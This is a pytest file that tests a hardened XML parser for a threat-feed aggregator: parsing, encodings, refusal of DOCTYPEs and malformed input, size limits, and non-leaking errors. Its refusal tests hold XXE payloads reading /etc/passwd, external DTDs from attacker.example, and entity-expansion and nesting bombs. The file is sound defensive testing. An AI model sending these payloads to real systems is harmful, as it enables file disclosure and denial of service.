import ast
import time
import tracemalloc
from pathlib import Path

import pytest

import threat_feed_aggregator
from threat_feed_aggregator.safe_xml import MAX_DEPTH, MAX_NODES, XmlError, parse

FEEDS = Path(__file__).parent / "fixtures" / "feeds"
PRIVATE_VALUE = "hunter2"


def refusal(document: bytes) -> str:
    with pytest.raises(XmlError) as error:
        parse(document)
    # The original error can quote the document.
    assert error.value.__cause__ is None
    assert error.value.__context__ is None or error.value.__suppress_context__
    return str(error.value)


# What a document becomes


def test_an_element_has_a_name_attributes_and_children() -> None:
    root = parse(b'<feed kind="news" lang="en"><entry/><entry/><link/></feed>')

    assert root.name == "feed"
    assert root.attributes == {"kind": "news", "lang": "en"}
    assert [child.name for child in root.children] == ["entry", "entry", "link"]


def test_names_carry_their_namespace() -> None:
    root = parse(
        b'<a:feed xmlns:a="http://www.w3.org/2005/Atom" xmlns="urn:default" xml:lang="en">'
        b'<entry a:rel="self"/><a:entry/></a:feed>'
    )

    assert root.name == "{http://www.w3.org/2005/Atom}feed"
    assert root.attributes == {"{http://www.w3.org/XML/1998/namespace}lang": "en"}
    first, second = root.children
    assert first.name == "{urn:default}entry"
    assert first.attributes == {"{http://www.w3.org/2005/Atom}rel": "self"}
    assert second.name == "{http://www.w3.org/2005/Atom}entry"


def test_text_is_everything_inside_in_document_order() -> None:
    root = parse(b"<p>Hello <b>big <i>wide</i></b> world<br/>!</p>")

    assert root.text() == "Hello big wide world!"
    assert root.children[0].text() == "big wide"


def test_escapes_and_cdata_become_the_characters_they_stand_for() -> None:
    root = parse(b"<t>&lt;b&gt; &amp; &quot;&apos; &#65;&#x416; <![CDATA[<i>&amp;</i>]]></t>")

    assert root.text() == "<b> & \"' AЖ <i>&amp;</i>"


def test_comments_and_processing_instructions_are_ignored() -> None:
    root = parse(b'<?xml-stylesheet href="style.xsl"?><a><!-- note -->one<?pi two?></a>')

    assert root.text() == "one"
    assert root.children == []


def test_find_returns_the_first_child_with_one_of_the_names() -> None:
    root = parse(b"<item><link>1</link><title>2</title><link>3</link></item>")

    title = root.find("title")
    link = root.find("guid", "link")
    assert title is not None
    assert title.text() == "2"
    assert link is not None
    assert link.text() == "1"
    assert root.find("guid") is None
    assert [child.text() for child in root.findall("link")] == ["1", "3"]
    assert [child.text() for child in root.findall("title", "link")] == ["1", "2", "3"]
    assert root.findall("guid") == []


def test_find_does_not_look_below_the_children() -> None:
    root = parse(b"<channel><image><title>logo</title></image></channel>")

    assert root.find("title") is None


@pytest.mark.parametrize(
    "document",
    [
        "<t>Привіт</t>".encode(),
        b"\xef\xbb\xbf" + "<t>Привіт</t>".encode(),
        '<?xml version="1.0" encoding="UTF-8"?><t>Привіт</t>'.encode(),
        '<?xml version="1.0" encoding="UTF-16"?><t>Привіт</t>'.encode("utf-16"),
        '<?xml version="1.0" encoding="windows-1251"?><t>Привіт</t>'.encode("cp1251"),
        '<?xml version="1.0" encoding="KOI8-U"?><t>Привіт</t>'.encode("koi8-u"),
    ],
)
def test_the_encoding_the_document_declares_is_used(document: bytes) -> None:
    assert parse(document).text() == "Привіт"


# What is refused


@pytest.mark.parametrize(
    "doctype",
    [
        "<!DOCTYPE a>",
        "<!DOCTYPE a []>",
        '<!DOCTYPE a [<!ENTITY e "text">]>',
        '<!DOCTYPE a [<!ENTITY e SYSTEM "file:///etc/passwd">]>',
        '<!DOCTYPE a [<!ENTITY % p SYSTEM "https://attacker.example/x.dtd"> %p;]>',
        '<!DOCTYPE a SYSTEM "https://attacker.example/x.dtd">',
        '<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">',
        "<!DOCTYPE a [<!ELEMENT a ANY>]>",
    ],
)
def test_a_document_with_a_doctype_is_refused(doctype: str) -> None:
    # Every entity attack starts by declaring an entity, and that takes a DOCTYPE.
    assert refusal(f"{doctype}<a>text</a>".encode()) == "a DOCTYPE is not allowed"


@pytest.mark.parametrize("fixture", sorted(path.name for path in FEEDS.glob("hostile-*.xml")))
def test_the_hostile_documents_are_refused(fixture: str) -> None:
    assert refusal((FEEDS / fixture).read_bytes()) == "a DOCTYPE is not allowed"


def test_there_are_hostile_documents_to_test_with() -> None:
    assert len(list(FEEDS.glob("hostile-*.xml"))) == 4


def test_an_external_entity_reads_no_file(tmp_path: Path) -> None:
    secret = tmp_path / "secret.txt"
    secret.write_text(PRIVATE_VALUE)
    document = f'<!DOCTYPE a [<!ENTITY e SYSTEM "{secret.as_uri()}">]><a>&e;</a>'.encode()

    assert PRIVATE_VALUE not in refusal(document)


def test_entity_expansion_is_stopped_before_it_costs_anything() -> None:
    document = (FEEDS / "hostile-billion-laughs.xml").read_bytes()

    tracemalloc.start()
    started = time.monotonic()
    try:
        refusal(document)
        _current, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()

    assert time.monotonic() - started < 1
    assert peak < 1024 * 1024


@pytest.mark.parametrize(
    "document",
    [
        b"",
        b"   ",
        b"just text",
        b"<a>",
        b"<a></b>",
        b"<a/><b/>",
        b"<a>&nbsp;</a>",  # an entity HTML has and XML does not
        b"<a>&undefined;</a>",
        b"<a b=1/>",
        b"<a>\x00</a>",
        b"<a:b/>",  # a prefix that is not declared
        b'<?xml version="1.0" encoding="no-such-encoding"?><a/>',
        b"\xff\xfe\x00",
    ],
)
def test_a_document_that_is_not_well_formed_is_refused(document: bytes) -> None:
    assert refusal(document).startswith("invalid XML, line ")


def test_nesting_has_a_limit() -> None:
    def nested(depth: int) -> bytes:
        return b"<a>" * depth + b"</a>" * depth

    assert parse(nested(MAX_DEPTH)).name == "a"
    assert refusal(nested(MAX_DEPTH + 1)) == "the document is nested too deeply"
    # A bomb of open tags, with no end: stopped at the limit and not at the end of input.
    assert refusal(b"<a>" * 1_000_000) == "the document is nested too deeply"


def test_the_number_of_elements_has_a_limit() -> None:
    def flat(children: int) -> bytes:
        return b"<a>" + b"<b/>" * children + b"</a>"

    assert len(parse(flat(MAX_NODES - 1)).children) == MAX_NODES - 1
    assert refusal(flat(MAX_NODES)) == "the document has too many elements"


def test_attributes_count_towards_the_limit() -> None:
    def wide(attributes: int) -> bytes:
        return b"<a " + b" ".join(b'x%d=""' % number for number in range(attributes)) + b"/>"

    assert len(parse(wide(MAX_NODES - 1)).attributes) == MAX_NODES - 1
    assert refusal(wide(MAX_NODES)) == "the document has too many elements"


def test_an_error_does_not_repeat_the_document() -> None:
    assert PRIVATE_VALUE not in refusal(f"<a {PRIVATE_VALUE}><{PRIVATE_VALUE}></a>".encode())


# The rest of the package


def test_nothing_else_in_the_package_parses_xml() -> None:
    xml_modules = {"xml", "lxml", "defusedxml", "feedparser", "bs4", "html5lib"}
    package = Path(threat_feed_aggregator.__file__).parent
    offenders = []
    for path in package.rglob("*.py"):
        if path.name == "safe_xml.py":
            continue
        for node in ast.walk(ast.parse(path.read_text())):
            if isinstance(node, ast.Import):
                names = [alias.name for alias in node.names]
            elif isinstance(node, ast.ImportFrom) and node.level == 0:
                names = [node.module or ""]
            else:
                continue
            offenders += [
                f"{path.name}: {name}" for name in names if name.split(".")[0] in xml_modules
            ]

    assert offenders == []
